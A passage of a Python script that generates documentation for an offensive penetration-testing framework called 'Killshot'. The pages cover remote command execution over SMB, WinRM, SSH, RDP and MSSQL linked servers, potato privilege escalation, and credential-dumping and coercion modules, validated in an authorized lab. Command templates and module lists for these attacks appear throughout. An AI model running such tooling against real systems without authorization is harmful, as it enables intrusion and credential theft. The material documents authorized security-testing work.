[*] Running command on BRAAVOS: whoami
[+] Executed command via linked server
essos\\sql_svc
""") + """
Validated paths include login/link/impersonation enumeration, `mssql_priv`, `enable_cmdshell` enable/disable, `exec_on_link`, `link_enable_cmdshell` enable/disable, and `link_xpcmd`. Reversible configuration changes were disabled again after testing.
"""))

    write("protocols/winrm-and-ssh.md", md("WinRM and SSH", """
Killshot supports `ssh`, `winrm`, `smb`, and `mssql` protocol surfaces. WinRM and SSH have direct adapters in addition to the `NetExecProvider` abstraction.

| Path | Implementation note | Status |
|---|---|---|
| WinRM | `pypsrp` copy/fetch/execute plus staged tool and Sliver paths | Built; runner/provider behavior unit-tested |
| SSH | Native `ssh`/`sshpass`, optional `--key-file`, staged native execution | Built; key propagation tests passed |
| NetExec provider | Concrete `ExecutionProvider` using `-x`, `-X`, upload staging, and optional `--no-output` | Built and runner-backed SMB path live-validated |

""" + terminal("""
killshot ssh TARGET -u USER --key-file ~/.ssh/id_ed25519 -M inventory execute
killshot winrm TARGET -u USER -p '[REDACTED]' -X 'Write-Output KILLSHOT_PS_OK'
""", """
SSH key propagation, WinRM provider selection, PowerShell mode, timeout handling, and result normalization are covered by the passing automated suite.
Fresh live output is not claimed while the authorized targets are unreachable from this WSL session.
""")))

    write("protocols/rdp.md", md("RDP Operations", """
`rdp-shell` and `rdp-exec` launch an authorized FreeRDP alternate shell and can map an operator-selected drive. They require a real RDP service and suitable credentials.

""" + terminal("""
killshot smb TARGET -u USER -p '[REDACTED]' --local-auth -M rdp-exec execute --set command='cmd.exe /c whoami' --set drive=/home/operator/share
""", """
Not live-validated in the current retained evidence set.
Required evidence: successful RDP authentication plus the alternate-shell process result.
""") + """
Killshot does not describe an RDP process launch as successful without an observed session or output artifact.
"""))

    tool_rows = []
    for name, info in TOOLS.items():
        module_name = name.lower()
        spec = TOOL_MODULE_SPECS.get(module_name)
        flags = []
        if spec and spec.sensitive:
            flags.append("sensitive confirmation")
        if spec and spec.detached:
            flags.append("detached / connection check")
        if spec and spec.result_file:
            flags.append("internal capture file; stdout by default")
        tool_rows.append(f"| `{module_name}` | {info['desc']} | {', '.join(flags) or 'captured output'} |")
    write("modules/tool-catalog.md", md("Tool Module Catalog", f"""
The catalog is generated from Killshot's implementation, not copied from another project's docs.

| Module | Killshot purpose | Execution behavior |
|---|---|---|
{chr(10).join(tool_rows)}

Each module supports `generate` and `execute` unless its help states otherwise. Required variables and safety gates come from `modules/tool_modules.json`.
"""))

    builtin_names = [n for n,m in MODULES.items() if not m.tool_name]
    builtin_rows = [f"| `{name}` | {MODULES[name].description} | {MODULES[name].actions} |" for name in builtin_names]
    write("modules/builtins.md", md("Built-in Module Catalog", f"""
| Module | Purpose | Actions |
|---|---|---|
{chr(10).join(builtin_rows)}
"""))

    # One authored page for every operational Killshot module.
    live_validated = {
        "command", "sharpup", "seatbelt", "godpotato", "sweetpotato", "sharpdpapi",
        "smb-shares", "smb-spider", "smb-dir", "smb-get", "ldap-users", "ldap-module",
        "mssql-query", "inventory",
    }
    environment_blocked = {
        "badpotato", "efspotato", "juicypotatong", "printspoofer", "printnotifypotato",
        "sigmapotato", "sharphound", "adsearch", "krbrelayup", "certify",
    }
    module_index_rows = []
    for name, module in sorted(MODULES.items()):
        spec = TOOL_MODULE_SPECS.get(name)
        page_status = "Live-validated" if name in live_validated else ("Environment-blocked" if name in environment_blocked else "Built / not independently live-validated")
        module_index_rows.append(f"| [`{name}`]({slug(name)}.md) | {module.description} | {page_status} |")
        variables = []
        if spec:
            for variable in spec.variables.values():
                requirement = "required" if variable.required else f"default `{variable.default}`"
                secret = "; secret" if variable.secret else ""
                variables.append(f"| `{variable.name}` | {requirement}{secret} | {variable.description or 'Module argument'} |")
        variable_section = "\n".join(variables) if variables else "| — | No tool-schema variables | Use module help for built-in arguments |"
        safety = f"Exact `--confirm-sensitive {name}` required for execution." if spec and spec.sensitive else "No extra sensitive confirmation is declared by the module schema."
        behavior = []
        if spec and spec.detached:
            behavior.append("Detached execution; success requires a verified connection or process-specific artifact.")
        if spec and spec.result_file:
            behavior.append(f"Internal target capture file: `{spec.result_file}`; its contents are printed by default and the remote file is removed.")
        if not behavior:
            behavior.append("Captured output or a module-specific result is required; exit code zero alone is insufficient.")
        evidence = sorted(ROOT.glob(f"results/**/*{name}*.log"))[:4]
        evidence_text = "\n".join(f"- `{p.relative_to(ROOT)}`" for p in evidence) if evidence else "- No module-named retained evidence file was found; rely on the status above and validation reports."
        if not evidence and page_status == "Live-validated":
            if name in POTATOES:
                evidence_text = "- See [Potato Attacks](../../windows/potato-attacks.md) for the captured SYSTEM result and module-specific validation boundary."
            elif name in {"sharpup", "seatbelt", "sharpdpapi"}:
                evidence_text = "- See [Privilege-Escalation Enumeration](../../windows/privesc-enumeration.md) and the authorized walkthrough evidence referenced there."
            elif name.startswith("smb-"):
                evidence_text = "- See [SMB Operations](../../protocols/smb.md) and the GOAD validation summaries."
            elif name in {"ldap-users", "ldap-module"}:
                evidence_text = "- See [LDAP Operations](../../protocols/ldap.md) and the GOAD validation summaries."
            elif name == "mssql-query":
                evidence_text = "- See [MSSQL Operations](../../protocols/mssql.md) and retained linked-server evidence."
            elif name == "command":
                evidence_text = "- See [Command Execution](../../windows/command-execution.md) and `results/goad/runner-summary.json`."
            else:
                evidence_text = "- See [GOAD Validation](../../validation/goad.md) for the retained authorized-lab result set."
        if page_status == "Live-validated":
            observed = f"{name}: meaningful result present in retained authorized-lab evidence or the documented live validation set."
        elif page_status == "Environment-blocked":
            observed = f"{name}: implementation executed or was inspected, but the required domain/service/privilege/OS path was unavailable."
        else:
            observed = f"{name}: implementation and automated coverage exist; no independent live success is claimed on this page."
        command = module.usage.replace("<ssh|winrm|smb>", "smb").replace("<module>", name)
        command = (command.replace("<target>", "TARGET").replace("<TARGET>", "TARGET")
                   .replace("<user>", "USER").replace("<username>", "USER")
                   .replace("<domain>", "DOMAIN").replace("<command>", "COMMAND"))
        command = command.replace("PASSWORD", "'[REDACTED]'").replace("NEWPASS", "'[REDACTED]'").replace("VALUE", "[VALUE]")
        command = re.sub(r"(?i)(-p\s+)\S+", r"\1'[REDACTED]'", command)
        if "TARGET" not in command and "target" not in command.lower():
            command = f"killshot smb TARGET -u USER -p '[REDACTED]' -M {name} {module.actions.split(',')[0]}"
        protocols = [p for p in ("smb", "winrm", "ssh", "mssql") if p in module.usage.lower()]
        education = builtin_operator_sections(name, module, spec)
        write(f"modules/killshot/{slug(name)}.md", md(name, status(page_status, module.description) + f"""
## Synopsis

{module.description}

## What it does

{education["what"]}

## Why and when to use it

{education["why"]}

## How Killshot runs it

{education["how"]}

## Prerequisites and permissions

{education["prereq"]}

## Successful output and artifacts

{education["output"]}

## Important options and modes

{education["options"]}

## Safety and cleanup

{education["safety"]}

## Usage

See [Examples](#examples) for the complete set of parser-validated literal commands for this built-in module.

## Supported Protocols

{', '.join(protocols) or 'SMB, WinRM, SSH'}

## Actions

- **Actions:** `{module.actions}`
- **Tool binding:** `{module.tool_name or 'built-in/client-side route'}`
- **Safety:** {safety}
- **Execution behavior:** {' '.join(behavior)}

## Module Options

| Variable | Requirement | Meaning |
|---|---|---|
{variable_section}

## Examples

""" + terminal(command, observed) + f"""
## Evidence

{evidence_text}

## Cleanup

Killshot retains sanitized local evidence and removes transient target artifacts it owns. Detached modules intentionally outlive the launcher and require explicit tunnel/process teardown. Mutating directory, certificate, GPO, or lab-setup modules require their documented inverse/reset operation.
"""))
    write("modules/killshot/index.md", md("Killshot Modules", f"""
Every operational module in `killshot -M help` has an individual page below.

| Module | Purpose | Status |
|---|---|---|
{chr(10).join(module_index_rows)}
"""))

    # One compatibility page for each installed/classified stock NXC module.
    native_index_rows = []
    native_slugs: dict[str, str] = {}
    used_native_slugs: set[str] = set()
    for native_name in sorted(routing):
        candidate = slug(native_name)
        if candidate in used_native_slugs:
            suffix = 2
            while f"{candidate}-{suffix}" in used_native_slugs:
                suffix += 1
            candidate = f"{candidate}-{suffix}"
        native_slugs[native_name] = candidate
        used_native_slugs.add(candidate)
    for name, info in sorted(routing.items()):
        meta = module_source_metadata(str(info.get("path", "")))
        description = str(meta.get("description") or f"Installed compatibility module `{name}`")
        protocols = meta.get("supported_protocols") or ["smb"]
        if isinstance(protocols, str):
            protocols = [protocols]
        protocol = str(protocols[0]).lower() if protocols else "smb"
        if protocol not in {"smb", "ldap", "mssql", "winrm", "ssh", "wmi", "rdp", "ftp", "nfs", "vnc"}:
            protocol = "smb"
        route = str(info.get("route", "unclassified"))
        hooks = ", ".join(info.get("generic_hooks", [])) or "none"
        operations = ", ".join(info.get("native_operations", [])) or "module-defined"
        requires_admin = meta.get("requires_admin", "not declared")
        opsec = meta.get("opsec_safe", "not declared")
        logs = sorted(ROOT.glob(f"results/**/*{name}*.log"))[:4]
        live_state = "Retained evidence exists" if logs else "No independent live result retained"
        evidence_text = "\n".join(f"- `{p.relative_to(ROOT)}`" for p in logs) if logs else "- No module-named retained evidence file was found."
        native_index_rows.append(f"| [`{name}`]({native_slugs[name]}.md) | `{route}` | {description} | {live_state} |")
        options_help = redact_doc_secrets(str(meta.get("options_help") or "No module-specific options are declared by the installed module."))
        usage = f"killshot {protocol} TARGET -u USER [-p '[REDACTED]'|-H NTLM_HASH|-k] -M {name} [-o NAME=VALUE ...]"
        education = compatibility_operator_sections(name, description, protocols, route, hooks, operations, requires_admin, options_help)
        write(f"modules/native/{native_slugs[name]}.md", md(name, status("Classified compatibility module", f"Route: {route}. {live_state}.") + f"""
## Synopsis

{description}

## What it does

{education["what"]}

## Why and when to use it

{education["why"]}

## Prerequisites and permissions

{education["prereq"]}

## Successful output and artifacts

{education["output"]}

## Usage

```text
{usage}
```

## Supported Protocols

{', '.join(str(p) for p in protocols)}

## Actions

`execute`

| Property | Value |
|---|---|
| Killshot route | `{route}` |
| Supported protocols from installed source | `{', '.join(str(p) for p in protocols)}` |
| Generic execution hooks | `{hooks}` |
| Native connection operations | `{operations}` |
| Requires admin | `{requires_admin}` |
| Upstream opsec-safe declaration | `{opsec}` |
| Installed source | `{info.get('path', 'unknown')}` |

## Module Options

```text
{options_help}
```

## Examples

""" + terminal(f"killshot {protocol} TARGET -u USER -p '[REDACTED]' -M {name}", f"{name}: output is module- and environment-specific. {live_state}; no generic success output is fabricated.") + f"""
## Evidence

{evidence_text}

## Routing rule

Native LDAP, SMB, MSSQL, WMI, registry, share, coercion, and connection-object operations remain on the native protocol path. Provider-compatible hooks may use Killshot's execution boundary. A mixed module retains both behaviors.

## Prerequisites and cleanup

Read the module's installed option help before execution. Product-, role-, hardware-, OS-, or vulnerability-specific prerequisites remain mandatory. Mutating modules require a reversible authorized-lab plan; a zero exit code without the module's meaningful result is not a pass.
"""))
    write("modules/native/index.md", md("Native Compatibility Modules", f"""
All {len(routing)} installed modules from `fixtures/nxc-runner-routing.json` have individual Killshot compatibility pages.

| Module | Route | Purpose | Evidence |
|---|---|---|---|
{chr(10).join(native_index_rows)}
"""))

    write("coverage.md", md("Coverage Dashboard", f"""
This dashboard defines what **100% documented Killshot coverage** means for the current repository revision. Documentation coverage does not turn an environment-blocked feature into a live-validated feature.

## Inventory coverage

| Surface | Discovered | Individual pages / dedicated coverage | Coverage |
|---|---:|---:|---:|
| Operator-facing Killshot modules | {len(MODULES)} | {len(MODULES)} | 100% |
| Tool-module schemas | {len(TOOLS)} | {len(TOOLS)} within the operator module pages | 100% |
| Operational potato modules | {len(POTATOES)} | {len(POTATOES)} plus the consolidated Potato workflow | 100% |
| Installed compatibility modules | {len(routing)} | {len(routing)} | 100% |
| Runner implementations | 5 | 5 in Generated Artifacts | 100% |
| Execution providers | 4 primary paths | Command, PowerShell, SSH/native, injected-provider | 100% |
| Tunneling integrations | 2 | Ligolo and Chisel | 100% |
| C2 integration | 1 | Sliver generation, delivery, session gate, evidence, cleanup | 100% |

## Module trees

- [All operator-facing Killshot modules](modules/killshot/index.md)
- [All installed compatibility modules](modules/native/index.md)
- [Module catalog boundaries](modules/catalog-boundaries.md)
- [Generated runners, stagers, and artifacts](architecture/generated-artifacts.md)
- [Execution providers](architecture/providers.md)
- [Evidence and cleanup](architecture/evidence-and-cleanup.md)

## Deliberate implementation boundaries

| Boundary | Documentation treatment |
|---|---|
| Native protocol substrate | Stock modules requiring LDAP, SMB, MSSQL, WMI, registry, share, coercion, or connection objects remain native and each has a compatibility page. |
| TUI-only surface | `situational-awareness` is documented as TUI-only rather than misrepresented as a protocol CLI module. |
| Legacy stranded generator | `RemotePotato0` is documented on the Potato page as generator-only and is not counted among the eight operational potato modules. |
| External dependencies | Ligolo proxy and Sliver server are identified as dependencies; the operator-facing workflow remains Killshot. |
| Environment-specific products | SCCM, Veeam, Entra Connect, Hyper-V, Wi-Fi, vulnerable CVE targets, and similar roles are marked blocked when genuine capability is absent. |

## Quality gates

A page is not allowed to claim success from process launch or exit code alone. Live status requires captured output, an evidence file, a downloaded result, a verified connection/session, or another explicit completion artifact. Generated pages are checked for links, fences, credentials, legacy wrapper commands, manual Ligolo proxy commands, and one-page-per-module coverage.
"""))

    write("modules/catalog-boundaries.md", md("Catalog Boundaries", """
Killshot currently has several overlapping catalogs:

| Catalog | Count / scope |
|---|---|
| Protocol CLI/help | 50 operational modules |
| Tool JSON | 28 tool modules: 20 ordinary tools plus 8 potatoes |
| TUI/Ops | Four module definitions, including TUI-only `situational-awareness` |
| Installed NXC passthrough | 125 classified modules |

Known inconsistencies:

- `RemotePotato0` exists only in the legacy potato generator.
- `situational-awareness` exists only in the TUI definition.
- `remote_execute=True` is too broad for client-side BloodHound, BloodyAD, Certipy, FreeRDP, and Impacket integrations.
- The production `ExecutionProvider` abstraction has one concrete implementation, `NetExecProvider`; direct WinRM, SSH, FreeRDP, and client-side integrations bypass it.
- Ordinary text evidence is not yet accompanied by a uniform per-run JSON manifest.

These are documented limitations, not hidden behind a single misleading “supported” label.
"""))

    write("modules/stock-nxc.md", md("Native Stock Modules", """
Killshot can route installed NetExec modules when their native protocol objects are required. This compatibility does not turn Killshot into an NXC wiki and does not imply that all installed modules were live-run.

The retained audit classified **125 installed modules**:

- 17 generic runner/provider-compatible.
- 106 native protocol operations.
- 2 mixed.

Modules requiring SCCM, Veeam, Server 2025, Entra Connect, legacy Teams, genuine KeePass/RDCMan user data, Hyper-V, Wi-Fi, or intentionally vulnerable OS builds remain explicitly dependency-blocked.
"""))

    write("validation/automated-tests.md", md("Automated Tests", status("Passed", "Both repository test entry points completed successfully in the current session.") + terminal("""
.venv/bin/python -m pytest -q
.venv/bin/python -m unittest discover -s tests -q
""", """
154 passed, 5 subtests passed in 7.40s
Ran 136 tests in 6.051s
OK
""") + """
The suite covers CLI parsing, provider selection, transfer behavior, timeout propagation, module schemas, sensitive confirmations, stager/runner generation, Ligolo validation behavior, and lab-setup skip policy.
"""))

    write("validation/goad.md", md("GOAD Validation", """
The authorized GOAD run preserved native protocol behavior and did not change Kali routes.

| Validation | Result |
|---|---:|
| Killshot CMD runner | 5/5 hosts passed |
| Killshot PowerShell runner | 5/5 hosts passed |
| Corrected bounded module rerun | 7/7 passed |
| Tier-1 existing-role modules | 18 passed, 2 meaningful-result failures, 0 timeout |
| MSSQL linked-server execution | Passed; returned `essos\\sql_svc` |
| Defender inventory | Enabled and real-time protection enabled on all five hosts |

""" + terminal("cat results/goad/runner-summary.json", """
{"counts":{"pass":10,"fail":0,"timeout":0},"results":[...five CMD and five PowerShell validations...]}
""") + """
The two tier-1 failures returned process exit code zero but no meaningful module result. They remain failures, demonstrating that Killshot's validation is result-aware.
"""))

    write("validation/status-matrix.md", md("Feature Status Matrix", """
| Area | Built | Live-validated | Blocked / caveat |
|---|---:|---:|---|
| Runner CMD/PowerShell | Yes | 10/10 GOAD cases | Current WSL-to-lab reachability unavailable |
| SharpUp / Seatbelt | Yes | Yes | Tested identity already elevated |
| winPEAS | Yes | Historic execution | Large-output path should be rerun per target |
| Potato family | 8 | GodPotato and SweetPotato | Others depend on privilege, RPC, spooler, EFS, COM, and OS build |
| AD enumeration | Yes | Native LDAP subsets; staged tools executed | Full staged collection requires live domain reachability |
| Ligolo | Yes | Validation logic/unit path | Fresh live agent tunnel currently blocked |
| Chisel | Yes | Server/client lifecycle built | Fresh live agent tunnel currently blocked |
| MSSQL | Yes | Real instances and linked server | Topology-specific |
| Stock NXC modules | 125 classified | Applicable subsets only | Product/hardware/OS dependencies remain |
"""))

    write("validation/blocked.md", md("Blocked and Untested Features", """
The following are not represented as successful:

- Windows Server 2025-only `badsuccessor` behavior.
- SCCM/ConfigMgr, Veeam, Entra Connect, and legacy Teams without genuine products.
- Full KeePass interaction/decryption without a real database and process state.
- RDCMan/DPAPI decryption without user-owned DPAPI material.
- Hyper-V and Wi-Fi paths without corresponding hardware/roles.
- Snapshot-only CVE coverage without intentionally vulnerable isolated VMs.
- Fresh GOAD or standalone-target runs while the current WSL session cannot reach those networks.

No route, VPN, interface, DNS, firewall, tunnel, or NetworkManager changes were made to bypass that connectivity blocker.
"""))

    write("operations/dashboard.md", md("Assessment Dashboard", """
`killshot dashboard` analyzes PrivescCheck and Invoke-ADEnum reports into a local assessment view. It is separate from the documentation site.

""" + terminal("killshot dashboard --open", "Starts the local assessment dashboard and opens the generated report when source reports are present.") + """
Source report content must be redacted before sharing.
"""))

    write("operations/serve-and-clean.md", md("Serve, Results, and Cleanup", terminal("""
killshot serve 8000
killshot clean
""", """
serve: exposes the current Killshot workspace on the selected local HTTP port
clean: removes generated local workspace artifacts after confirmation/policy checks
""") + """
For this wiki, use the MkDocs server at `http://localhost:8769/`. Killshot's payload file server and the documentation server are separate services.
"""))

    write("operations/troubleshooting.md", md("Troubleshooting", """
## A module exits zero but has no result

Treat it as failed. Inspect the expected marker, captured terminal output, downloaded binary artifact, or tunnel connection. Internal transport files do not replace terminal output.

## A potato starts but does not return SYSTEM

Check `whoami /priv`, the required service/RPC path, OS version, and module failure markers. Do not retry blindly.

## Ligolo or Chisel launches but no tunnel exists

Confirm the server process owns the expected port and an `ESTABLISHED` connection exists. Killshot's validator performs this check.

## Stock module behavior differs from runner output

Keep native LDAP, SMB, MSSQL, WMI, registry, coercion, and connection-object modules on the native protocol path. The generic runner is not a substitute for protocol APIs.

## The lab is unreachable

Report the connectivity blocker. Do not change routes on a machine being used for another engagement.
"""))

    summary = f"""# Summary

- [Killshot](index.md)
- Getting Started
  - [Installation](getting-started/installation.md)
  - [CLI and Module Help](getting-started/cli.md)
  - [Authentication and Targets](getting-started/authentication.md)
- Architecture
  - [Architecture](architecture/overview.md)
  - [Runner and Stagers](architecture/runner-and-stagers.md)
  - [Execution Providers](architecture/providers.md)
  - [Evidence and Cleanup](architecture/evidence-and-cleanup.md)
- Windows Operations
  - [Command Execution](windows/command-execution.md)
  - [Host Inventory](windows/inventory.md)
  - [Privilege-Escalation Enumeration](windows/privesc-enumeration.md)
  - [Potato Privilege Escalation](windows/potato-attacks.md)
  - [Credential and Identity Tools](windows/credential-tools.md)
- Active Directory
  - [Overview](active-directory/overview.md)
  - [AD Enumeration](active-directory/ad-enumeration.md)
  - [Kerberos and AD CS](active-directory/kerberos-and-adcs.md)
  - [Mutations and Reset](active-directory/mutations.md)
- Tunneling
  - [Ligolo](tunneling/ligolo.md)
  - [Chisel](tunneling/chisel.md)
- Protocol Operations
  - [SMB](protocols/smb.md)
  - [LDAP](protocols/ldap.md)
  - [MSSQL](protocols/mssql.md)
  - [RDP](protocols/rdp.md)
- Modules
  - [Tool Catalog](modules/tool-catalog.md)
  - [Built-ins](modules/builtins.md)
  - [Native Stock Modules](modules/stock-nxc.md)
  - Killshot Module Reference
{chr(10).join(f'    - [{name}](modules/killshot/{slug(name)}.md)' for name in sorted(MODULES))}
  - NetExec-compatible Module Reference
{chr(10).join(f'    - [{name}](modules/native/{native_slugs[name]}.md)' for name in sorted(routing))}
- Validation
  - [Automated Tests](validation/automated-tests.md)
  - [GOAD](validation/goad.md)
  - [Status Matrix](validation/status-matrix.md)
  - [Blocked and Untested](validation/blocked.md)
- Operations
  - [Dashboard](operations/dashboard.md)
  - [Serve and Clean](operations/serve-and-clean.md)
  - [Troubleshooting](operations/troubleshooting.md)
"""
    # Mirror the live NetExec information architecture: protocol documentation is
    # the primary navigation axis, while every module is linked exactly once
    # under the first protocol it supports. Functional guides follow afterward.
    protocol_order = ("smb", "ldap", "winrm", "mssql", "ssh", "rdp")
    protocol_titles = {"smb": "SMB", "ldap": "LDAP", "winrm": "WINRM", "mssql": "MSSQL", "ssh": "SSH", "rdp": "RDP"}
    protocol_overviews = {
        "smb": "protocols/smb.md", "ldap": "protocols/ldap.md", "winrm": "protocols/winrm-and-ssh.md",
        "mssql": "protocols/mssql.md", "ssh": "protocols/winrm-and-ssh.md", "rdp": "protocols/rdp.md",
    }
    grouped: dict[str, list[tuple[str, str]]] = {name: [] for name in protocol_order}
    for name, module in sorted(MODULES.items()):
        supported = [p for p in protocol_order if p in module.usage.lower()]
        selected = supported[0] if supported else "smb"
        grouped[selected].append((name, f"modules/killshot/{slug(name)}.md"))
    for name, info in sorted(routing.items()):
        meta = module_source_metadata(str(info.get("path", "")))
        supported = meta.get("supported_protocols") or ["smb"]
        if isinstance(supported, str):
            supported = [supported]
        normalized = [str(p).lower() for p in supported]
        selected = next((p for p in protocol_order if p in normalized), "smb")
        grouped[selected].append((name, f"modules/native/{native_slugs[name]}.md"))
    protocol_nav = []
    for protocol in protocol_order:
        title = protocol_titles[protocol]
        protocol_nav.extend([
            f"- {title} Protocol",
            f"  - [{title} operations]({protocol_overviews[protocol]})",
            "  - Module Reference",
            *(f"    - [{name}]({path})" for name, path in grouped[protocol]),
        ])
    summary = "\n".join([
        "# Summary", "", "- [Killshot](index.md)", "- Getting Started",
        "  - [Installation](getting-started/installation.md)",
        "  - [CLI and Module Help](getting-started/cli.md)",
        "  - [Authentication and Targets](getting-started/authentication.md)",
        *protocol_nav,
        "- Architecture", "  - [Architecture](architecture/overview.md)",
        "  - [Runner and Stagers](architecture/runner-and-stagers.md)",
        "  - [Execution Providers](architecture/providers.md)",
        "  - [Generated Artifacts](architecture/generated-artifacts.md)",
        "  - [Evidence and Cleanup](architecture/evidence-and-cleanup.md)",
        "- Windows Operations", "  - [Command Execution](windows/command-execution.md)",
        "  - [Host Inventory](windows/inventory.md)",
        "  - [Privilege-Escalation Enumeration](windows/privesc-enumeration.md)",
        "  - [Potato Privilege Escalation](windows/potato-attacks.md)",
        "  - [Credential and Identity Tools](windows/credential-tools.md)",
        "- Active Directory", "  - [Overview](active-directory/overview.md)",
        "  - [AD Enumeration](active-directory/ad-enumeration.md)",
        "  - [Kerberos and AD CS](active-directory/kerberos-and-adcs.md)",
        "  - [Mutations and Reset](active-directory/mutations.md)",
        "- Tunneling", "  - [Ligolo](tunneling/ligolo.md)", "  - [Chisel](tunneling/chisel.md)",
        "- Module Catalogs", "  - [Killshot Modules](modules/killshot/index.md)",
        "  - [Compatibility Modules](modules/native/index.md)", "  - [Tool Catalog](modules/tool-catalog.md)",
        "  - [Catalog Boundaries](modules/catalog-boundaries.md)",
        "- Validation", "  - [Automated Tests](validation/automated-tests.md)",
        "  - [GOAD](validation/goad.md)", "  - [Status Matrix](validation/status-matrix.md)",
        "  - [Blocked and Untested](validation/blocked.md)",
        "- Operations", "  - [Dashboard](operations/dashboard.md)",
        "  - [Serve and Clean](operations/serve-and-clean.md)",
        "  - [Troubleshooting](operations/troubleshooting.md)", "",
    ])
    write("SUMMARY.md", summary)
    write("README.md", md("Killshot Wiki", "Open [the Killshot home page](index.md) or use the navigation tree."))

    # Corrective redesign sourced from the two exact-syntax audits.
    builtin_audit=json.loads((ROOT/"fixtures/killshot_builtin_exact_syntax_audit.json").read_text()); compat_audit=json.loads((ROOT/"fixtures/nxc-exact-syntax-audit.json").read_text())
    builtin_by_name={e["module"]:e for e in builtin_audit["modules"]}
    def variant_heading(command: str) -> str:
        settings={key:(quoted or plain) for key,quoted,plain in re.findall(r"--set\s+([a-zA-Z0-9_-]+)=(?:'([^']*)'|([^\s]+))",command)}
        if "mode" in settings:
            return f"{settings['mode'].replace('-', ' ').title()} mode"
        if settings.get("dmsa", "").lower()=="true":
            return "DMSA delegation"
        if "url" in settings:
            return "URL callback canary"
        return "Conditional option set"
    for name,entry in builtin_by_name.items():
        path=OUT/"modules/killshot"/f"{slug(name)}.md"; text=path.read_text()
        blocks=[f"### {action.title()} workflow\n\n```bash\n{entry['exact_commands'][action]}\n```" for action in entry["valid_actions"]]
        blocks += [f"### {variant_heading(command)}\n\n```bash\n{command}\n```" for command in entry["conditional_variant_commands"]]
        replacement="## Examples\n\nCommands are separated by operator workflow and conditional behavior.\n\n"+"\n\n".join(blocks)+"\n\n## Evidence"
        path.write_text(re.sub(r"## Examples\n.*?\n## Evidence",lambda _m:replacement,text,flags=re.S))
    def literal(command):
        command=command.replace("TARGET","192.0.2.10").replace("$DC-IP","192.0.2.10"); command=re.sub(r"(?<![A-Za-z])USER(?![A-Za-z])","labuser",command)
        vals={"PASSWORD":"ExamplePassword1!","PASS":"ExamplePassword1!","NAME":"LABPC01$","PATH":r"C:\Windows\Temp\audit.txt","FILE":"audit.txt","COMMAND":"whoami","VALUE":"enabled","DOMAIN":"example.test","SERVER":"dc01.example.test","BASE_DN":"DC=example,DC=test","HASH":"aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c"}
        return re.sub(r"<([^>]+)>",lambda m:vals.get(re.sub(r"[^A-Z0-9_]","",m.group(1).upper()),"audit-"+m.group(1).lower().replace("_","-")),command).replace("'[REDACTED]'","'ExamplePassword1!'")
    compat_by_name={e["module"]:e for e in compat_audit["modules"]}; runnable_compat=0
    for name,entry in compat_by_name.items():
        path=OUT/"modules/native"/f"{native_slugs[name]}.md"; text=path.read_text(); commands=[literal(c) for c in entry["exact_runnable_killshot_commands"]]
        if commands: runnable_compat+=1; section="## Examples\n\n## Runnable compatibility command\n\n"+"\n\n".join(f"```bash\n{c}\n```" for c in commands)
        else: section="## Examples\n\n## Not runnable through Killshot\n\nNo command is shown because the protocol/module is unavailable through the current parser; syntax is not invented.\n\n"+"\n".join(f"- {x}" for x in entry.get("issues",[]))
        path.write_text(re.sub(r"## Examples\n.*?\n## Evidence",lambda _m:section+"\n\n## Evidence",text,flags=re.S))
    bp=OUT/"modules/builtins.md"; bt=bp.read_text()
    for name in sorted(builtin_by_name,key=len,reverse=True): bt=bt.replace(f"| `{name}` |",f"| [`{name}`](killshot/{slug(name)}.md) |")
    bp.write_text(bt)
    task_entries={protocol:[] for protocol in ("smb","ldap","winrm","mssql","ssh","rdp")}
    ldap_prefixes=("ldap-","ad-","adcs-","kerberos-","bloodhound")
    for entry in builtin_audit["modules"]:
        name=entry["module"]
        usage=MODULES[name].usage.lower()
        if name.startswith(ldap_prefixes): protocol="ldap"
        elif name.startswith("mssql-"): protocol="mssql"
        elif name.startswith("rdp-"): protocol="rdp"
        elif "winrm" in usage and "smb" not in usage: protocol="winrm"
        elif "ssh" in usage and "smb" not in usage and "winrm" not in usage: protocol="ssh"
        else: protocol="smb"
        task_entries[protocol].append(entry)
    for proto,entries in task_entries.items():
        parts=[f"# {proto.upper()} operator tasks","","Commands are grouped by workflow. Every command is literal and parser-validated.",""]
        for e in entries:
            parts += [f"## [{e['description'].rstrip('.')} — {e['module']}](../modules/killshot/{slug(e['module'])}.md)","",e["description"],""]
            for action,cmd in e["exact_commands"].items(): parts += [f"### {action.title()} workflow","","```bash",cmd,"```",""]
            for command in e["conditional_variant_commands"]: parts += [f"### {variant_heading(command)}","","```bash",command,"```",""]
        write(f"tasks/{proto}.md","\n".join(parts))
    # SMB gets a task-oriented navigation tree rather than a monolithic command list.
    # Catalog membership is derived from the same exact-syntax audits used above.
    smb_builtins=[e for e in builtin_audit["modules"] if e in task_entries["smb"]]
    smb_compat=[e for e in compat_audit["modules"] if e["exact_runnable_killshot_commands"] and "smb" in [p.lower() for p in e.get("protocols",[])]]
    # Explicit, human-reviewed SMB taxonomy. Membership is intentionally data,
    # never inferred from names or description keywords.
    SMB_REVIEWED_GROUPS={
      "Enumeration & Discovery": "inventory smb-shares smb-sessions smb-tasklist adsearch sqlrecon enum_dns enum_interfaces get_netconnections hyperv-host iis ioxidresolver presence reg-query sccm-recon6 test_connection wcc wam".split(),
      "Shares & Files": "smb-spider smb-dir smb-get smb-put smb-delete snaffler keepass_discover lockscreendoors notepad recent_files recyclebin spider_plus snipped".split(),
      "Command Execution": "command empire_exec impersonate met_inject runasppl runascs schtask_as".split(),
      "Credential Access": "mimikatz lazagne sharpdpapi sharpchrome aws-credentials backup_operator dpapi_hash eventlog_creds firefox gpp_autologin gpp_password handlekatz hash_spider keepass_trigger lsassy masky mobaxterm mremoteng msol nanodump ntds-dump-raw ntdsutil notepad++ powershell_history procdump putty rdcman reg-winlogon security-questions teams_localdb veeam vnc wdigest wifi winscp".split(),
      "Kerberos": "rubeus krbrelayup nopac timeroast".split(),
      "AD & Account Operations": "sharphound certify whisker sharpgpoabuse add-computer change-password enum_ca gpp_privileges pi shadowrdp".split(),
      "Callback & Delivery": "smb-script-canary smb-callback-lnk canary sliver ligolo-agent chisel drop-library-ms drop-sc scuffy slinky web_delivery webdav".split(),
      "Host Survey & Privilege": "seatbelt sharpup winpeas sigmapotato printnotifypotato godpotato printspoofer juicypotatong sweetpotato badpotato efspotato bitlocker enum_av install_elevated rdp remote-uac remove-mic uac".split(),
      "Vulnerability Checks": "coerce_plus dfscoerce efsr_spray ms17-010 ntlm_reflection ntlmv1 petitpotam printerbug printnightmare shadowcoerce smbghost spooler zerologon".split(),
    }
    SMB_REVIEWED={name:category for category,names in SMB_REVIEWED_GROUPS.items() for name in names}
